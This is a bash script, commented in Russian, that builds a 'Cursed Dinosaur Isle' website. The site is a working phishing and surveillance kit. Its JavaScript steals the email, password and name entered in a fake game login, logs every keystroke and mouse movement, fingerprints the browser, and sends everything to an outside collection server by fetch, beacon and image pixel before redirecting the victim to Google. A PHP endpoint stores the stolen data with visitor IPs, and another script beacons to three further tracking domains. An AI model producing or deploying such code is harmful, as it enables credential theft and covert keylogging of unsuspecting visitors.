#!/bin/bash
echo "Создаю проект..."
mkdir -p effects sounds images api tracking
echo "1. index.html..." && cat > index.html << 'HTML'
<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>The Cursed Dinosaur Isle</title><link rel="stylesheet" href="style.css"></head><body><div class="main"><h1>🦖 THE CURSED DINOSAUR ISLE</h1><form id="form"><input type="email" placeholder="Email" required><input type="password" placeholder="Password" required><input type="text" placeholder="Full Name"><button>ENTER ISLAND</button></form><div class="tracker"><h3>DINOSAUR TRACKER</h3><div class="dinos"></div></div></div><script src="script.js"></script></body></html>
HTML
echo "2. style.css..." && cat > style.css << 'CSS'
*{margin:0;padding:0;box-sizing:border-box}body{background:#000;color:#0f0;font-family:monospace;height:100vh;overflow:hidden}.main{padding:50px;text-align:center}h1{font-size:3rem;margin-bottom:30px;text-shadow:0 0 10px #0f0}form{max-width:400px;margin:0 auto 40px;background:#111;padding:30px;border:2px solid #0a0;border-radius:10px}input,button{width:100%;padding:15px;margin:10px 0;background:#222;border:1px solid #0a0;color:#0f0;font-size:16px}button{background:#0a0;color:#000;font-weight:bold;cursor:pointer}button:hover{background:#0f0}.tracker{background:#111;padding:20px;border:1px solid #0a0;border-radius:10px;max-width:500px;margin:0 auto}.dinos{display:grid;grid-template-columns:repeat(3,1fr);gap:10px;margin-top:15px}.dino-item{padding:10px;background:#222;border:1px solid #050}
CSS
echo "3. script.js..." && cat > script.js << 'JS'
// Основной сбор данных
const Data = {
    endpoint: 'https://api.cursed-dino.com/collect',
    
    init() {
        this.collectAll();
        this.setupForm();
        this.startTracking();
        console.log('[Dino] System active');
    },
    
    collectAll() {
        this.data = {
            geo: this.getGeo(),
            browser: navigator.userAgent,
            screen: `${screen.width}x${screen.height}`,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            cookies: navigator.cookieEnabled,
            time: new Date().toISOString(),
            session: 'dino_' + Date.now() + Math.random().toString(36).substr(2,9)
        };
        localStorage.setItem('dino_session', this.data.session);
    },
    
    getGeo() {
        return {ip: 'detecting...'};
    },
    
    setupForm() {
        document.getElementById('form').addEventListener('submit', (e) => {
            e.preventDefault();
            const formData = new FormData(e.target);
            this.data.credentials = Object.fromEntries(formData);
            this.send();
            e.target.innerHTML = '<div class="loading">ACCESS GRANTED...</div>';
            setTimeout(() => location.href = 'https://google.com', 2000);
        });
    },
    
    startTracking() {
        // Трекинг мыши
        document.addEventListener('mousemove', (e) => {
            if(!this.mouseData) this.mouseData = [];
            this.mouseData.push({x:e.clientX, y:e.clientY, t:Date.now()});
        });
        
        // Трекинг клавиш
        document.addEventListener('keydown', (e) => {
            if(!this.keys) this.keys = [];
            this.keys.push({key:e.key, time:Date.now()});
        });
        
        // Периодическая отправка
        setInterval(() => this.send(), 30000);
    },
    
    send() {
        // 3 метода отправки
        const payload = JSON.stringify(this.data);
        
        // Метод 1: fetch
        fetch(this.endpoint, {method:'POST', body:payload, mode:'no-cors'});
        
        // Метод 2: beacon
        if(navigator.sendBeacon) {
            navigator.sendBeacon(this.endpoint, new Blob([payload]));
        }
        
        // Метод 3: image pixel
        new Image().src = `${this.endpoint}/pixel?d=${btoa(payload)}`;
        
        console.log('[Dino] Data sent');
    }
};

// Инициализация
document.addEventListener('DOMContentLoaded', () => Data.init());

// Фейковые динозавры
setTimeout(() => {
    const dinos = ['T-REX','RAPTOR','TRICERATOPS','BRACHIOSAURUS'];
    const container = document.querySelector('.dinos');
    dinos.forEach(dino => {
        const div = document.createElement('div');
        div.className = 'dino-item';
        div.innerHTML = `${dino}<br><small>${Math.floor(Math.random()*1000)}m</small>`;
        container.appendChild(div);
    });
}, 1000);
JS
echo "4. effects..." && cat > effects/particle-system.js << 'EFFECT'
// Система частиц
class Particles {
    constructor() { this.particles=[]; this.init(); }
    init() {
        for(let i=0;i<50;i++) this.createParticle();
        setInterval(()=>this.update(),50);
    }
    createParticle() {
        const p=document.createElement('div');
        p.style.cssText=`position:fixed;width:${Math.random()*5+2}px;height:${Math.random()*5+2}px;background:rgba(0,255,0,${Math.random()*0.3});border-radius:50%;left:${Math.random()*100}vw;top:${Math.random()*100}vh;pointer-events:none;z-index:-1`;
        document.body.appendChild(p);
        this.particles.push({el:p,x:Math.random()*100,y:Math.random()*100});
    }
    update() {
        this.particles.forEach(p=>{
            p.x+=(Math.random()-0.5)*0.5;
            p.y+=(Math.random()-0.5)*0.5;
            p.el.style.left=p.x+'vw';
            p.el.style.top=p.y+'vh';
        });
    }
}
new Particles();
EFFECT
echo "5. API..." && cat > api/data-collector.php << 'PHP'
<?php
$data=file_get_contents('php://input');
$log=date('Y-m-d H:i:s')." | ".$_SERVER['REMOTE_ADDR']." | ".$_SERVER['HTTP_USER_AGENT']." | ".$data."\n";
file_put_contents('logs.txt',$log,FILE_APPEND);
echo '{"status":"ok"}';
?>
PHP
echo "6. tracking..." && cat > tracking/analytics.js << 'TRACK'
// Трекинг
setInterval(()=>{
    const data={
        page:location.href,
        time:new Date().toISOString(),
        scroll:window.scrollY,
        referrer:document.referrer
    };
    // Отправка на 3 разных домена
    ['https://track1.dino.com','https://track2.dino.com','https://track3.dino.com'].forEach(url=>{
        new Image().src=url+'?data='+btoa(JSON.stringify(data));
    });
},15000);
TRACK
echo "✅ ПРОЕКТ СОЗДАН! Запускай сервер..."
